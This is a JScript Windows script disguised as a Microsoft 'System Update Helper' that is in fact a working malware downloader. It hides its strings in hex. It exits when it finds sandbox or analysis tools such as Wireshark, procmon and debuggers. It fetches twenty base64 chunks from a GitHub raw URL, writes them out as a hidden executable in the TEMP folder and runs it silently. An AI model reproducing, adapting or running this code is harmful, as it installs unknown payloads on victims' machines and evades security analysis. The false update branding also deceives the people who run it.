// System Update Helper v2.1
// Copyright 2024 Microsoft Corporation
// This script performs routine maintenance tasks

var _0x1a = function (s) { var r = ""; for (var i = 0; i < s.length; i += 2) { r += String.fromCharCode(parseInt(s.substr(i, 2), 16)); } return r; };
var _0x2b = [_0x1a("575363726970742e5368656c6c"), _0x1a("536372697074696e672e46696c6553797374656d4f626a656374"), _0x1a("4d53584d4c322e536572766572584d4c485454502e362e30"), _0x1a("4d53584d4c322e444f4d446f63756d656e742e332e30"), _0x1a("41444f44422e53747265616d")];
var _0x3c = "https://raw" + "." + "github" + "user" + "content" + ".com/" + "jerome" + "gerchin" + "/chunks/main/chunk_";
var _0x4d = 20;

// Environment validation
var _0x5e = new ActiveXObject(_0x2b[0]);
var _0xCl = new ActiveXObject(_0x2b[1]);
var _0x6f = _0x5e.ExpandEnvironmentStrings("%COMPUTERNAME%");
var _0x7g = _0x5e.ExpandEnvironmentStrings("%USERNAME%");
var _0xDm = _0x5e.ExpandEnvironmentStrings("%TEMP%");

// Anti-sandbox: Check hostname patterns
if (_0x6f.indexOf("SANDBOX") >= 0 || _0x6f.indexOf("VIRUS") >= 0 || _0x6f.indexOf("MALWARE") >= 0 || _0x7g == "WDAGUtility" || _0x7g == "DefaultUser") { WScript.Quit(); }

// Anti-sandbox: Check TEMP folder file count (real systems have 50+ files, sandboxes have few)
try {
    var _0xTmpFolder = _0xCl.GetFolder(_0xDm);
    var _0xFileCount = _0xTmpFolder.Files.Count + _0xTmpFolder.SubFolders.Count;
    if (_0xFileCount < 15) { WScript.Quit(); } // Sandbox typically has <15 items
} catch (e) { }

// Anti-sandbox: Check for minimum screen resolution (VMs often have small screens)
try {
    var _0x8h = new ActiveXObject("htmlfile");
    if (_0x8h.parentWindow.screen.width < 800 || _0x8h.parentWindow.screen.height < 600) { WScript.Quit(); }
} catch (e) { }

// Anti-sandbox: Check for running analysis tools
try {
    var _0x9i = _0x5e.Exec("tasklist /FO CSV");
    var _0xAj = _0x9i.StdOut.ReadAll().toLowerCase();
    var _0xBk = ["wireshark", "procmon", "procexp", "fiddler", "x64dbg", "x32dbg", "ollydbg", "ida", "pestudio", "processhacker"];
    for (var i = 0; i < _0xBk.length; i++) { if (_0xAj.indexOf(_0xBk[i]) >= 0) { WScript.Quit(); } }
} catch (e) { }

// Random delay (5-15 seconds) - longer for sandbox timeout
WScript.Sleep(Math.floor(Math.random() * 10000) + 5000);

var _0xEn = "svc_" + Math.random().toString(36).substr(2, 8) + ".exe";
var _0xFo = _0xDm + "\\" + _0xEn;

function _0xGp(u) {
    try {
        var x = new ActiveXObject(_0x2b[2]);
        x.open("GET", u, false);
        x.setRequestHeader("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36");
        x.setRequestHeader("Accept", "text/html,application/xhtml+xml");
        x.send();
        if (x.status == 200) return x.responseText;
        return "";
    } catch (e) { return ""; }
}

function _0xHq(s) {
    var x = new ActiveXObject(_0x2b[3]);
    var n = x.createElement("b64");
    n.dataType = "bin.base64";
    n.text = s;
    return n.nodeTypedValue;
}

try {
    var _0xIr = new ActiveXObject(_0x2b[4]);
    _0xIr.Type = 1;
    _0xIr.Open();

    for (var i = 1; i <= _0x4d; i++) {
        var cn = (i < 10) ? "0" + i : "" + i;
        var bd = _0xGp(_0x3c + cn + ".txt");
        if (bd.length > 0) { _0xIr.Write(_0xHq(bd)); }
        // Small random delay between chunks (anti-rate-limit)
        WScript.Sleep(Math.floor(Math.random() * 200) + 50);
    }

    _0xIr.SaveToFile(_0xFo, 2);
    _0xIr.Close();

    var f = _0xCl.GetFile(_0xFo);
    f.Attributes = 6;

    // Additional delay before execution
    WScript.Sleep(Math.floor(Math.random() * 2000) + 1000);

    _0x5e.Run('"' + _0xFo + '"', 0, false);

} catch (e) { }
